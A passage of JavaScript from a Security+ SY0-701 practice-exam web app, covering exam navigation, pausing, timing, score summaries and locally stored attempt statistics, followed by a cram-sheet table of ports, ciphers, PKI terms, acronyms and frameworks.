      if(isExamLive()&&!S.reviewMode&&!S.reviewPhase&&S.pauseStart===null&&S.currentIdx<S.questions.length-1)nextQ();
    },180);
  }
}
function prevClick(){
  if(S.reviewMode){reviewPrev();return;}
  if(S.pauseStart!==null||S.reviewPhase)return;
  prevQ();
}
function nextClick(){
  if(S.reviewMode){reviewNext();return;}
  if(S.pauseStart!==null||S.reviewPhase)return;
  if(S.currentIdx>=S.questions.length-1){openExamReview();return;}
  nextQ();
}

// ============================================================
// MID-EXAM ITEM REVIEW PHASE
// ============================================================
function openExamReview(){
  if(S.pauseStart!==null||S.reviewPhase||S.reviewMode)return;
  recordQuestionTime(S.questions[S.currentIdx]?.id);
  _qStartTime=null;
  S.reviewPhase=true;
  S.revFilter='all';
  document.getElementById('exam-screen').setAttribute('data-ephase','review');
  renderExamReview('all');
}
function closeExamReview(){
  S.reviewPhase=false;
  document.getElementById('exam-screen').setAttribute('data-ephase','item');
  const q=S.questions[S.currentIdx];
  if(q)startQuestionTimer(q.id);
}
function filterExamReview(f){renderExamReview(f);}

// ============================================================
// LEAVE & SAVE · FULLSCREEN · FOCUS GUARD
// ============================================================
function openLeaveConfirm(){
  if(S.reviewMode){backToDashboardFromReview();return;}
  openModal('modal-exit');
}
function leaveExamSaved(){
  closeModal('modal-exit');
  recordQuestionTime(S.questions[S.currentIdx]?.id);
  if(S.pauseStart!==null){
    S.pausedMs+=Date.now()-S.pauseStart;
    $('paused-badge').classList.add('hidden');
  }
  S.pauseStart=null;
  saveExamSnapshot();
  abandonLiveExam();
  S.pauseStart=null;
  restartExam();
}
function toggleFullscreen(){
  if(document.fullscreenElement){document.exitFullscreen().catch(()=>{});}
  else if(document.documentElement.requestFullscreen){document.documentElement.requestFullscreen().catch(()=>{});}
}
function updateFsLabel(){
  const el=$('fs-label');
  if(el)el.textContent=document.fullscreenElement?'Exit':'Fullscreen';
}
document.addEventListener('fullscreenchange',updateFsLabel);

let _wasHidden=false;
document.addEventListener('visibilitychange',()=>{
  if(!isExamLive()||S.pauseStart!==null)return;
  if(PREFS.focusNotice===false)return;
  if(document.hidden){_wasHidden=true;}
  else if(_wasHidden){
    _wasHidden=false;
    const n=$('focus-notice');
    if(n)n.classList.add('show');
  }
});
function dismissFocusNotice(){const n=$('focus-notice');if(n)n.classList.remove('show');}

window.addEventListener('beforeunload',e=>{
  if(isExamLive()){e.preventDefault();e.returnValue='';}
});

// ============================================================
// PER-QUESTION TIME TRACKING
// ============================================================
const _questionTimings = {}; // qid → total seconds spent
let _qStartTime = null;

function recordQuestionTime(qid) {
  if (_qStartTime && qid) {
    const elapsed = Math.floor((Date.now() - _qStartTime) / 1000);
    _questionTimings[qid] = (_questionTimings[qid] || 0) + elapsed;
  }
}

function startQuestionTimer(qid) {
  _qStartTime = Date.now();
}

// ============================================================
// PAUSE / RESUME
// ============================================================
function togglePause() {
  if (S.reviewMode) return;
  if (S.pauseStart === null) pauseExam();
  else resumeExam();
}

function pauseExam() {
  if (S.pauseStart !== null) return;
  const active = document.querySelector('.screen.active');
  if (!active || active.id !== 'exam-screen') return;
  S.pauseStart = Date.now();
  if (S.timerHandle) { clearInterval(S.timerHandle); S.timerHandle = null; }
  const q = S.questions[S.currentIdx];
  if (q) { recordQuestionTime(q.id); _qStartTime = null; }
   $('pause-overlay').classList.add('open');
   $('pause-label').textContent = 'Resume';
   $('tb-pause-btn').setAttribute('aria-label','Resume exam');
   $('tb-pause-btn').classList.add('paused');
   $('paused-badge').classList.remove('hidden');
   saveExamSnapshot();
 }

function resumeExam() {
  if (S.pauseStart === null) return;
  S.pausedMs += Date.now() - S.pauseStart;
  S.pauseStart = null;
   $('pause-overlay').classList.remove('open');
   $('pause-label').textContent = 'Pause';
   $('tb-pause-btn').setAttribute('aria-label','Pause exam');
   $('tb-pause-btn').classList.remove('paused');
   $('paused-badge').classList.add('hidden');
   const q = S.questions[S.currentIdx];
  if (q) startQuestionTimer(q.id);
  startTimer();
}

// ============================================================
// STUDY SESSION SUMMARY
// ============================================================
function buildStudySummary() {
  const domainPerf = {};
  const objPerf = {};

  S.questions.forEach(q => {
    const d = q.domain;
    const obj = q.obj || 'unknown';
    const score = computeScore(q);

    if (!domainPerf[d]) domainPerf[d] = { correct: 0, total: 0 };
    domainPerf[d].total++;
    if (score >= 0.7) domainPerf[d].correct++;

    if (!objPerf[obj]) objPerf[obj] = { correct: 0, total: 0, domain: d };
    objPerf[obj].total++;
    if (score >= 0.7) objPerf[obj].correct++;
  });

  // Find weak objectives (< 70% correct, at least 1 question)
  const weakObjs = Object.entries(objPerf)
    .filter(([_, s]) => s.total >= 1 && s.correct / s.total < 0.7)
    .sort((a, b) => (a[1].correct / a[1].total) - (b[1].correct / b[1].total))
    .slice(0, 5);

  // Store for "missed questions" mode
  window._missedQuestions = S.questions.filter(q => computeScore(q) < 1);
  window._weakDomains = Object.entries(domainPerf)
    .filter(([_, s]) => s.total >= 1 && s.correct / s.total < 0.7)
    .map(([d]) => d);

  return { domainPerf, weakObjs };
}

function showStudySummary() {
  recordAttempt('study');
  const { domainPerf, weakObjs } = buildStudySummary();
  const totalQ = S.questions.length;
  const correct = S.questions.filter(q => computeScore(q) >= 0.999).length;
  const partial = S.questions.filter(q => { const sc=computeScore(q); return sc>0 && sc<0.999; }).length;
  const skipped = S.questions.filter(q => !isAnswered(q.id)).length;
  const pct = totalQ ? Math.round(correct / totalQ * 100) : 0;
  const timeUsed = S.startTime ? Math.floor(((S.endTime || Date.now()) - S.startTime - (S.pausedMs || 0)) / 1000) : 0;
  $('r-domains-h').textContent='Performance by domain';$('r-pbqs-h').textContent='Performance-based questions';
  $('r-retake-lbl').textContent='New session, same settings';
  document.getElementById('results-screen').dataset.kind='study';
  setResultRing(pct,pct>=70,'correct',0.7*360,(S.sessionLabel||'Study session')+' · complete');
  const avgTime = totalQ ? Math.round(timeUsed / totalQ) : 0;

  // Inject a study-specific results view
  const scoreEl = document.getElementById('r-score');
  scoreEl.textContent = pct + '%';
  scoreEl.className = `score-val ${pct >= 70 ? 'pass' : 'fail'}`;

  const pfEl = document.getElementById('r-pf');
  pfEl.textContent = pct >= 70 ? 'On track' : 'Needs review';
  pfEl.className = `pass-fail-badge ${pct >= 70 ? 'pass' : 'fail'}`;

  document.getElementById('r-raw').textContent =
    `${correct}/${totalQ} correct · Avg ${avgTime}s/question`;
  document.getElementById('r-headline').textContent = 'Session complete';
  document.getElementById('r-sub').textContent =
    pct >= 70
      ? 'Strong result. A timed full form is the next real test.'
      : 'Work through the objectives listed below, then retest.';

  const st=_resultStats();
  if(_resultContext(st)) document.getElementById('r-sub').textContent += ' · '+_resultContext(st);

  // Domain breakdown
  const domEl = document.getElementById('r-domains');
  domEl.innerHTML = '';
  Object.entries(domainPerf).forEach(([d, s]) => {
    if (!s.total) return;
    const pctD = Math.round(s.correct / s.total * 100);
    const pass = pctD >= 70;
    domEl.innerHTML += `
      <div class="db-row">
        <div class="db-row-header">
          <span>${esc(domLabel(d))}</span>
          <span class="db-pct ${pass ? 'pass' : 'fail'}">${pctD}% <small>${s.correct}/${s.total}</small></span>
        </div>
        <div class="db-bar-bg">
          <div class="db-bar-fill ${pass ? 'pass' : 'fail'}" style="width:${pctD}%"></div>
          <div class="db-threshold-line"></div>
        </div>
      </div>
    `;
  });

  renderObjectiveReport();
  _renderPbqCard(S.questions.filter(q=>String(q.type).startsWith('pbq')).map(q=>({q,score:computeScore(q)})));

  showScreen('results-screen');
}

// Make sure no two consecutive questions test same sub-objective in buildExamQuestions
const _origBuild = buildExamQuestions;
// (Objective deduplication is handled by Fisher-Yates shuffle + domain weighting above)

// ============================================================
// APP SHELL: STATS · ROUTER · TABS · SETTINGS (fresh UX layer)
// ============================================================
const PREFS_KEY='appPrefs';
const PREFS=Object.assign({amber:900,red:300,focusNotice:true,autoAdvance:false,pbqFirst:true,examLayout:'auto',examMeta:false},(()=>{try{return JSON.parse(localStorage.getItem(PREFS_KEY)||'null')||{};}catch(e){return{};}})());
function savePrefs(){try{localStorage.setItem(PREFS_KEY,JSON.stringify(PREFS));}catch(e){}}

const ATTEMPTS_KEY='sy0701_attempts_v2', STATS_KEY='sy0701_stats';
function _loadJson(k,d){try{return JSON.parse(localStorage.getItem(k))??d;}catch(e){return d;}}
function _saveJson(k,v){try{localStorage.setItem(k,JSON.stringify(v));}catch(e){}}

function recordAttempt(mode){
  if(!S.questions||!S.questions.length)return;
  let correct=0, weightedPts=0, weightedMax=0;
  const perDom={};
  const items=S.questions.map(q=>{
    const sc=computeScore(q);
    const ok=sc>=0.999;
    const w=String(q.type||'').startsWith('pbq')?2:1;
    weightedPts+=sc*w; weightedMax+=w;
    if(ok)correct++;
    const pd=perDom[q.domain]||(perDom[q.domain]={n:0,ok:0});
    pd.n++;if(ok)pd.ok++;
    const it={id:q.id,d:q.domain,type:q.type,ok,sc:Math.round(sc*100)/100,sec:Math.round(_questionTimings[q.id]||0)};
    if(q.obj)it.obj=q.obj; if(S.hintUsed&&S.hintUsed.has(q.id))it.h=true;
    return it;
  });
  const rec={mode,timing:S.timing||'standard',limit:S.timeLimit||null,at:Date.now(),key:'k'+Date.now().toString(36)+Math.random().toString(36).slice(2,8),variant:S.examVariant||null,label:S.sessionLabel||null,track:S.examTrack||'701',total:items.length,correct,
    score:weightedMax?Math.round(weightedPts/weightedMax*100):0,
    dur:Math.round(((S.endTime||Date.now())-(S.startTime||Date.now())-(S.pausedMs||0))/1000),items};
  const attempts=_loadJson(ATTEMPTS_KEY,[]);attempts.push(rec);
  while(attempts.length>200)attempts.shift();
  _saveJson(ATTEMPTS_KEY,attempts);
  const stats=_loadJson(STATS_KEY,{});
  items.forEach(it=>{
    const st=stats[it.id]||(stats[it.id]={a:0,w:0,last:false});
    st.a++;if(!it.ok)st.w++;st.last=it.ok;st.d=it.d;st.type=it.type;
  });
  _saveJson(STATS_KEY,stats);
  if(cloudCfg())setTimeout(()=>{cloudSyncNow();},300);
}

function weakestDomains(n){
  const agg={};
  _loadJson(ATTEMPTS_KEY,[]).forEach(a=>(a.items||[]).forEach(it=>{
    const g=agg[it.d]||(agg[it.d]={n:0,ok:0});
    g.n++;if(it.ok)g.ok++;
  }));
  return Object.entries(agg).map(([d,g])=>({d,acc:g.ok/g.n,n:g.n}))
    .filter(x=>x.n>=3).sort((a,b)=>a.acc-b.acc).slice(0,n||2);
}

function missedLastTime(){
  const a=_loadJson(ATTEMPTS_KEY,[]);
  const last=a.length?a[a.length-1]:null;return last&&Array.isArray(last.items)?last.items.filter(i=>!i.ok).map(i=>i.id):[];
}
function everMissed(){
  const st=_loadJson(STATS_KEY,{});
  return Object.entries(st).filter(([,v])=>v.w>0).map(([k])=>k);
}

// ---------- LAUNCH ENGINE ----------
function _resetForLaunch(cfg){
  clearInterval(S.timerHandle);S.timerHandle=null;
  S.mode=cfg.mode||'study';S.currentIdx=0;S.reviewMode=false;S.reviewPhase=false;S.reviewFilter='all';
  S.flags=new Set();S.answers={};S.startTime=Date.now();S.endTime=null;
  S.timeWarnShown=false;S.hintUsed=new Set();S.hintPick={};S.pausedMs=0;S.pauseStart=null;
  S.struck={};S.hl={};S.timing='standard';
  S.timeLimit=cfg.timeLimit||null;
  Object.keys(_questionTimings).forEach(k=>delete _questionTimings[k]);
  S.studyCount=cfg.count||20;S.studyDomain=cfg.domain||'all';
  S.launchOpts=cfg.launchOpts||(cfg.pbq===false?{mcq:true,pbq:false}:{mcq:true,pbq:true,pbqCount:cfg.pbqCount!=null?cfg.pbqCount:2});
  S.examFocus=cfg.focus||null;S.examVariant=cfg.variant||1;S.sessionLabel=cfg.label||null;
  S.examTrack=cfg.track==='801'?'801':'701';S.sy801Tag=cfg.tag||null;
  _syncTrackChrome();
  $('paused-badge').classList.add('hidden');
  const prevEl=$('x-prev');if(prevEl)prevEl.disabled=true;
  const _ex=document.getElementById('exam-screen');
  _ex.setAttribute('data-ephase','item');
  _ex.removeAttribute('data-review-mode');
  const _pill=$('tb-score-pill'); if(_pill)_pill.innerHTML='';
  const _rl=$('tb-review-label'); if(_rl)_rl.textContent='Review';
}
let _pendingCfg=null;
function launchSession(cfg){
  if(isExamLive()){
    if(confirm('An exam is already running. Abandon it and start a new session?'))abandonLiveExam();
    else return;
  }
  if(hasExamSnapshot()){_pendingCfg=cfg;openModal('modal-resume');return;}
  _launchOrBrief(cfg);
}
// Exam-mode sessions open on a briefing screen; the clock starts on "Start exam".
let _briefCfg=null;
function _launchOrBrief(cfg){
  if(cfg&&cfg.mode==='exam'&&!cfg.briefed){openBriefing(cfg);return;}
  _doLaunch(cfg);
}
function _baseLimit(cfg){ return cfg.baseLimit||cfg.timeLimit||5400; }
function _pressureLimit(base){ return Math.max(300,Math.round(base*75/90/60)*60); }
function openBriefing(cfg){
  _briefCfg=JSON.parse(JSON.stringify(cfg));
  const base=_baseLimit(_briefCfg);
  const fixed=(_briefCfg.launchOpts||{}).explicitIds;
  let n=90,pbq=0;
  if(Array.isArray(fixed)){n=fixed.length;}
  else if(_briefCfg.track==='801'){n=90;pbq=null;}
  else {pbq=(pbqForms()[(_briefCfg.variant||1)-1]||[]).length;}
  const timing=PREFS.timing==='pressure'?'pressure':'standard';
  const mins=x=>Math.round(x/60);
  const b=$('brief-body'); if(!b)return _doLaunch(Object.assign(cfg,{briefed:true}));
  b.innerHTML=`
    <div class="brief-kicker">${esc(_briefCfg.track==='801'?'SY0-801 preview':'SY0-701')}</div>
    <h2 class="brief-title" id="brief-title">${esc(_briefCfg.label||'Exam')}</h2>
    <dl class="brief-facts">
      <div><dt>Questions</dt><dd>${n}${pbq?` <small>incl. ${pbq} PBQs</small>`:''}</dd></div>
      <div><dt>Time</dt><dd id="brief-time">${mins(timing==='pressure'?_pressureLimit(base):base)} min</dd></div>
      <div><dt>Pass mark</dt><dd>750 <small>of 900</small></dd></div>
    </dl>
    <div class="brief-row"><span class="brief-label">Timing</span>
      <div class="seg" role="radiogroup" aria-label="Timing">
        <button type="button" role="radio" class="seg-b${timing==='standard'?' on':''}" aria-checked="${timing==='standard'}" data-on-click="setBriefTiming('standard')">Standard · ${mins(base)} min</button>
        <button type="button" role="radio" class="seg-b${timing==='pressure'?' on':''}" aria-checked="${timing==='pressure'}" data-on-click="setBriefTiming('pressure')">Pressure · ${mins(_pressureLimit(base))} min</button>
      </div></div>
    <ul class="brief-aids">
      <li><kbd>P</kbd> pause the clock</li>
      <li><kbd>F</kbd> flag for review</li>
      <li><kbd>Shift</kbd>+<kbd>A</kbd>–<kbd>D</kbd> strike out an option</li>
      <li>Select text, then <kbd>H</kbd> to highlight</li>
      <li>Hints are available and noted in your score report</li>
      <li><kbd>M</kbd> menu and question map · <kbd>?</kbd> all shortcuts</li>
    </ul>
    <p class="brief-note">Unanswered questions score zero, so answer everything before time runs out.</p>`;
  openModal('modal-brief');
  setTimeout(()=>{const s=$('brief-start');if(s)s.focus();},30);
}
function setBriefTiming(v){
  PREFS.timing=v==='pressure'?'pressure':'standard'; savePrefs();
  if(_briefCfg){ const c=_briefCfg; closeModal('modal-brief'); openBriefing(c); }
}
function cancelBrief(){ _briefCfg=null; closeModal('modal-brief'); }
function startBriefed(){
  if(!_briefCfg)return;
  const cfg=_briefCfg; _briefCfg=null; closeModal('modal-brief');
  const base=_baseLimit(cfg);
  cfg.briefed=true; cfg.baseLimit=base; cfg.timing=PREFS.timing==='pressure'?'pressure':'standard';
  cfg.timeLimit=cfg.timing==='pressure'?_pressureLimit(base):base;
  _doLaunch(cfg);
}
// Spread single-answer keys evenly across the letters for the whole session,
// in random order, so no letter dominates and long runs of one letter are rare.
function _balanceKeys(qs){
  const singles=qs.filter(q=>q.type==='mcq-single'&&Array.isArray(q.options)&&q.options.length>1);
  if(!singles.length)return;
  const L='ABCDEFGH';
  let slots=singles.map((q,i)=>i%q.options.length);
  slots=shuffle(slots);
  for(let i=1;i<slots.length;i++){ // break up runs of 4+ identical positions
    if(i>=3&&slots[i]===slots[i-1]&&slots[i]===slots[i-2]&&slots[i]===slots[i-3]){
      const j=slots.findIndex((v,k)=>k>i&&v!==slots[i]);if(j>0)[slots[i],slots[j]]=[slots[j],slots[i]];
    }
  }
  singles.forEach((q,i)=>{
    const target=Math.min(slots[i],q.options.length-1);
    const opts=q.options.slice();const ci=opts.findIndex(o=>o.correct);
    if(ci<0)return;
    const [c]=opts.splice(ci,1);opts.splice(target,0,c);
    const map={};opts.forEach((o,k)=>{map[o.id]=L[k];});
    q.options=opts.map((o,k)=>Object.assign({},o,{id:L[k]}));
    if(q.whyWrong){const w={};Object.entries(q.whyWrong).forEach(([k,v])=>{w[map[k]||k]=v;});q.whyWrong=w;}
  });
}
function _doLaunch(cfg){
  abandonLiveExam();
  _resetForLaunch(cfg);
  S.lastCfg=JSON.parse(JSON.stringify(cfg||{}));
  delete S.lastCfg.briefed; if(S.lastCfg.baseLimit){S.lastCfg.timeLimit=S.lastCfg.baseLimit;}
  S.timing=cfg.timing==='pressure'?'pressure':'standard';
  buildExamQuestions();
  _balanceKeys(S.questions);
  if(cfg.timeLimit)S.timeRemaining=cfg.timeLimit;
  S.showExplanations=cfg.explain!==undefined?!!cfg.explain:S.mode==='study';
  buildNavigator();
  showScreen('exam-screen');
  renderQ();
  startTimer();
  startSnapshotAutosave();
  saveExamSnapshot();
  _syncTrackChrome();
}
function resumeFromModal(){
  closeModal('modal-resume');
  if(!resumeExamFromSnapshot())startPendingLaunch();
}
function startPendingLaunch(){
  if(hasExamSnapshot())discardExamSnapshot();
  const cfg=_pendingCfg;_pendingCfg=null;
  _launchOrBrief(cfg||{mode:'study',count:20});
}
function retestIds(ids){
  const list=[...new Set(ids)].slice(0,25);
  if(!list.length)return;
  const idx=_qIndex();
  const track=list.some(id=>String(id).indexOf('sy801-')===0||(idx[id]&&idx[id].exam==='801'))?'801':'701';
  launchSession({mode:'study',count:list.length,explain:true,track,launchOpts:{mcq:false,pbq:false,explicitIds:list}});
}

// ============================================================
// CRAM SHEET: high-yield reference for SY0-701 (ports, acronyms,
// crypto, PKI, standards, governance, risk, IR, controls...).
// Each section: {id, title, cols, rows, tip}. Row[0] is the flashcard front.
// ============================================================
const REF_SECTIONS=[
{id:'ports',title:'Ports & protocols',cols:['Port','Protocol','Secure alternative / note'],tip:'Know which are cleartext and their secure replacement.',rows:[
['20, 21 TCP','FTP (data, control)','Cleartext. Use SFTP (22) or FTPS (989/990)'],
['22 TCP','SSH, SFTP, SCP','Encrypted remote shell and file transfer'],
['23 TCP','Telnet','Cleartext. Replace with SSH (22)'],
['25 TCP','SMTP (server to server)','STARTTLS on 25; client submission on 587'],
['49 TCP','TACACS+','Encrypts the whole payload; separates AAA'],
['53 TCP/UDP','DNS','UDP for queries, TCP for zone transfers. DoT 853, DoH 443'],
['67, 68 UDP','DHCP (server, client)','Mitigate rogue servers with DHCP snooping'],
['69 UDP','TFTP','No authentication or encryption'],
['80 TCP','HTTP','Cleartext. Use HTTPS (443)'],
['88 TCP/UDP','Kerberos','Ticket-based authentication in Active Directory'],
['110 TCP','POP3','Cleartext. POP3S is 995'],
['123 UDP','NTP','Time sync; essential for log correlation'],
['135 TCP','Microsoft RPC','Often abused for lateral movement'],
['137-139','NetBIOS','Legacy Windows naming and sessions'],
['143 TCP','IMAP','Cleartext. IMAPS is 993'],
['161, 162 UDP','SNMP (polling, traps)','Use SNMPv3 for authentication and encryption'],
['389 TCP','LDAP','Cleartext binds. LDAPS is 636'],
['443 TCP','HTTPS / TLS','Also DoH and many SSL VPNs'],
['445 TCP','SMB','File sharing; block from the internet'],
['465 TCP','SMTPS (implicit TLS)','Legacy secure SMTP'],
['500 UDP','IKE / ISAKMP','IPsec key exchange; 4500 UDP for NAT traversal'],
['514 UDP','Syslog','Cleartext. Syslog over TLS is 6514'],
['587 TCP','SMTP submission','Client to mail server, with STARTTLS'],
['636 TCP','LDAPS','LDAP over TLS'],
['853 TCP','DNS over TLS (DoT)','Encrypts DNS queries'],
['989, 990 TCP','FTPS (data, control)','FTP over TLS'],
['993 TCP','IMAPS','IMAP over TLS'],
['995 TCP','POP3S','POP3 over TLS'],
['1194 UDP','OpenVPN','Default OpenVPN port'],
['1433 TCP','Microsoft SQL Server','Never expose to the internet'],
['1521 TCP','Oracle database listener',''],
['1812, 1813 UDP','RADIUS (auth, accounting)','Encrypts only the password field'],
['3306 TCP','MySQL / MariaDB',''],
['3389 TCP','RDP','Put behind VPN or a gateway with MFA'],
['5060, 5061','SIP (cleartext, TLS)','VoIP signalling'],
['5985, 5986 TCP','WinRM (HTTP, HTTPS)','PowerShell remoting'],
['6514 TCP','Syslog over TLS','Secure log transport'],
]},
{id:'crypto',title:'Cryptography',cols:['Item','Type','Key facts'],tip:'Symmetric = speed and bulk data; asymmetric = key exchange and signatures; hashing = integrity.',rows:[
['AES','Symmetric block cipher','128-bit block; 128/192/256-bit keys; current standard'],
['DES','Symmetric block cipher','56-bit key; broken'],
['3DES','Symmetric block cipher','Three DES passes; deprecated'],
['ChaCha20','Symmetric stream cipher','Fast in software; used with Poly1305 in TLS 1.3'],
['RC4','Symmetric stream cipher','Broken; removed from TLS'],
['Blowfish / Twofish','Symmetric block ciphers','Blowfish is the basis of bcrypt'],
['RSA','Asymmetric','Factoring-based; 2048-bit minimum; encryption and signatures'],
['ECC','Asymmetric','Same strength as RSA with much smaller keys; good for mobile/IoT'],
['Diffie-Hellman (DH)','Key exchange','Agree a shared secret over an untrusted network; no authentication alone'],
['ECDHE / DHE','Ephemeral key exchange','New key per session = perfect forward secrecy'],
['DSA / ECDSA','Digital signature','Signing only, not encryption'],
['MD5','Hash','128-bit; collisions found; integrity checks only'],
['SHA-1','Hash','160-bit; deprecated'],
['SHA-2 (SHA-256/384/512)','Hash','Current standard'],
['SHA-3','Hash','Different internal design (Keccak)'],
['HMAC','Keyed hash','Integrity plus authenticity using a shared secret'],
['PBKDF2 / bcrypt','Key stretching','Slow down brute force of password hashes'],
['Salt','Hashing input','Unique random value per password; defeats rainbow tables'],
['Nonce / IV','Randomness','Number used once / initialisation vector; never reuse'],
['ECB mode','Block cipher mode','Identical blocks give identical ciphertext; avoid'],
['CBC mode','Block cipher mode','Chained blocks; needs a random IV'],
['GCM mode','Block cipher mode','AEAD: encryption plus integrity; used in TLS 1.2/1.3'],
['Perfect forward secrecy','Property','Stolen long-term key cannot decrypt past sessions'],
['Key escrow','Key management','Third party holds a copy of keys for recovery'],
['Key stretching','Technique','Repeated hashing to make each guess expensive'],
['Steganography','Obfuscation','Hide data inside images, audio or other files'],
['Tokenization','Obfuscation','Replace data with a token; original kept in a vault'],
['Data masking','Obfuscation','Hide part of the data (e.g. ****1234)'],
['Blockchain','Ledger','Hash-chained, distributed, tamper-evident record'],
]},
{id:'pki',title:'PKI & certificates',cols:['Term','Meaning','Exam angle'],tip:'Revocation, chain of trust and certificate types come up constantly.',rows:[
['CA','Certificate authority','Issues and signs certificates'],
['Root of trust','Trusted anchor (root CA or TPM)','Keep root CAs offline'],
['Intermediate CA','Signs leaf certificates for the root','Server must send it, or the chain breaks'],
['CSR','Certificate signing request','Contains the public key; the private key stays on the server'],
['CRL','Certificate revocation list','Periodically published list of revoked serials'],
['OCSP','Online Certificate Status Protocol','Real-time status of one certificate'],
['OCSP stapling','Server attaches signed OCSP response','Faster and more private than clients querying'],
['Certificate pinning','App only trusts a specific cert or key','Defeats rogue or mis-issued certificates'],
['Wildcard certificate','*.example.com','Covers one level of subdomains'],
['SAN certificate','Subject Alternative Name list','Covers several different names in one certificate'],
['Self-signed certificate','Signed by its own key','Not trusted by browsers; fine for internal testing'],
['DV / OV / EV','Domain / Organisation / Extended validation','Increasing identity checks by the CA'],
['Key compromise','Private key exposed','Revoke, reissue with a new key pair, investigate'],
['CER / DER / PEM','Certificate encodings','DER is binary; PEM is Base64 text'],
['PFX / P12','Certificate with private key','Password-protected bundle'],
['HSM','Hardware security module','Tamper-resistant key generation and storage'],
['TPM','Trusted Platform Module','Chip on the motherboard; disk keys, measured boot'],
['Secure enclave','Isolated area of the processor','Protects keys and biometrics from the main OS'],
['KMS','Key management service','Central creation, rotation and access control of keys'],
]},
{id:'acronyms',title:'High-yield acronyms',cols:['Acronym','Stands for','What to remember'],tip:'CompTIA lists hundreds; these are the ones that decide questions.',rows:[
['AAA','Authentication, Authorization, Accounting','RADIUS and TACACS+ provide it'],
['ABAC','Attribute-Based Access Control','Decisions on attributes (time, location, role)'],
['ACL','Access Control List','Ordered allow/deny rules; implicit deny at the end'],
['ALE','Annualized Loss Expectancy','SLE x ARO'],
['APT','Advanced Persistent Threat','Long-term, well-funded, often nation-state'],
['ARO','Annualized Rate of Occurrence','Expected events per year'],
['BIA','Business Impact Analysis','Identifies critical processes, RTO and RPO'],
['BPA','Business Partners Agreement','Shared profits, losses and responsibilities'],
['CASB','Cloud Access Security Broker','Visibility and policy for SaaS use'],
['CIA','Confidentiality, Integrity, Availability','The core security triad'],
['CVE','Common Vulnerabilities and Exposures','Identifier for a public vulnerability'],
['CVSS','Common Vulnerability Scoring System','0-10 severity score'],
['DAC','Discretionary Access Control','Owner decides who gets access'],
['DLP','Data Loss Prevention','Stops sensitive data leaving'],
['DMARC','Domain-based Message Authentication, Reporting and Conformance','Policy for mail that fails SPF/DKIM'],
['DKIM','DomainKeys Identified Mail','Signs email so receivers can verify it'],
['DNSSEC','DNS Security Extensions','Signs DNS records; does not encrypt them'],
['EDR / XDR','Endpoint / Extended Detection and Response','Behavioural detection, isolation, forensics'],
['FIM','File Integrity Monitoring','Detects changes to critical files'],
['IaC','Infrastructure as Code','Version-controlled, repeatable infrastructure'],
['IDS / IPS','Intrusion Detection / Prevention System','IDS alerts (passive); IPS blocks (inline)'],
['IoC','Indicator of Compromise','Evidence an attack happened'],
['MAC','Mandatory Access Control','Labels and clearances; users cannot change them'],
['MDM','Mobile Device Management','Enforce policy, wipe, containerise'],
['MFA','Multifactor Authentication','Two or more different factor types'],
['MOU / MOA','Memorandum of Understanding / Agreement','Statement of intent; MOA a little more formal'],
['MSA','Master Service Agreement','Umbrella terms for ongoing work'],
['MTBF / MTTR','Mean Time Between Failures / To Repair','Reliability vs recovery speed'],
['NAC','Network Access Control','Posture check before network access'],
['NDA','Non-Disclosure Agreement','Confidentiality obligation'],
['NGFW','Next-Generation Firewall','Application-aware, layer 7 inspection'],
['OSINT','Open-Source Intelligence','Public information used for recon'],
['PAM','Privileged Access Management','Vault, check out and record admin access'],
['RBAC','Role-Based Access Control','Permissions assigned to job roles'],
['RPO / RTO','Recovery Point / Time Objective','Data you can lose / time to restore service'],
['SAML','Security Assertion Markup Language','XML-based federated SSO'],
['SASE','Secure Access Service Edge','Cloud-delivered networking plus security'],
['SCAP','Security Content Automation Protocol','Standardised vulnerability and config checks'],
['SD-WAN','Software-Defined WAN','Centrally managed branch connectivity'],
['SDN','Software-Defined Networking','Separate control plane from data plane'],
['SIEM','Security Information and Event Management','Aggregate and correlate logs, alert'],
['SLA','Service Level Agreement','Measurable service targets and penalties'],
['SLE','Single Loss Expectancy','Asset value x exposure factor'],
['SOAR','Security Orchestration, Automation and Response','Playbooks that automate response'],
['SOW / WO','Statement of Work / Work Order','Specific deliverables for a project'],
['SPF','Sender Policy Framework','DNS list of servers allowed to send for a domain'],
['SSO','Single Sign-On','One login for many applications'],
['STIX / TAXII','Threat intel format / transport','Sharing indicators between organisations'],
['TOCTOU','Time-of-check to time-of-use','Race condition vulnerability'],
['UEBA','User and Entity Behaviour Analytics','Detects anomalous behaviour'],
['WAF','Web Application Firewall','Filters SQLi, XSS and other web attacks'],
['ZTNA','Zero Trust Network Access','Per-application access, replaces VPN'],
]},
{id:'standards',title:'Standards, frameworks & regulations',cols:['Name','What it is','Typical exam cue'],tip:'Match the scenario to the framework with the most direct mandate.',rows:[
['NIST CSF','Voluntary cybersecurity framework','Identify, Protect, Detect, Respond, Recover (CSF 2.0 adds Govern)'],
['NIST RMF / SP 800-53','Risk management framework and control catalogue','US federal systems'],
['NIST SP 800-61','Computer security incident handling guide','Incident response phases'],
['NIST SP 800-88','Media sanitization guidelines','Clear, purge, destroy'],
['ISO/IEC 27001','Certifiable ISMS standard','Organisation wants certification'],
['ISO/IEC 27002','Control guidance for 27001','Implementing controls'],
['ISO/IEC 27701','Privacy extension to 27001','Privacy information management'],
['ISO 31000','Risk management guidelines','Enterprise risk'],
['CIS Controls / Benchmarks','Prioritised controls / hardening guides','Secure configuration baselines'],
['SOC 2 Type I / II','Attestation on a service provider','Type I = design at a point in time; Type II = operating over a period'],
['PCI DSS','Payment card industry standard','Cardholder data; segmentation reduces scope'],
['GDPR','EU data protection regulation','Data subject rights, 72-hour breach notice'],
['HIPAA','US health data law','Protected health information'],
['SOX','US financial reporting law','Controls over financial statements'],
['OWASP Top 10','Web application risk list','Injection, broken access control'],
['MITRE ATT&CK','Knowledge base of adversary tactics and techniques','Mapping attacker behaviour'],
['Cyber Kill Chain','Seven-stage intrusion model','Recon to actions on objectives'],
['Diamond Model','Adversary, capability, infrastructure, victim','Intrusion analysis'],
]},
{id:'governance',title:'Governance, policy & agreements',cols:['Item','Definition','Tell-tale wording'],tip:'Policy = what and why; standard = mandatory specifics; procedure = how; guideline = recommended.',rows:[
['Policy','High-level management intent','"Management requires..."'],
['Standard','Mandatory, specific requirement','"All laptops must use AES-256"'],
['Procedure','Step-by-step instructions','"Steps to enrol a device"'],
['Guideline','Recommended, not mandatory','"Should consider..."'],
['Baseline','Approved minimum configuration','Audit servers against it'],
['AUP','Acceptable Use Policy','What users may do with company systems'],
['SOP','Standard operating procedure','Consistent repeatable process'],
['Playbook','Step-by-step response for a scenario','Phishing playbook in the SOC'],
['Change management','Approval, impact analysis, backout plan, maintenance window','Backout plan = how to revert'],
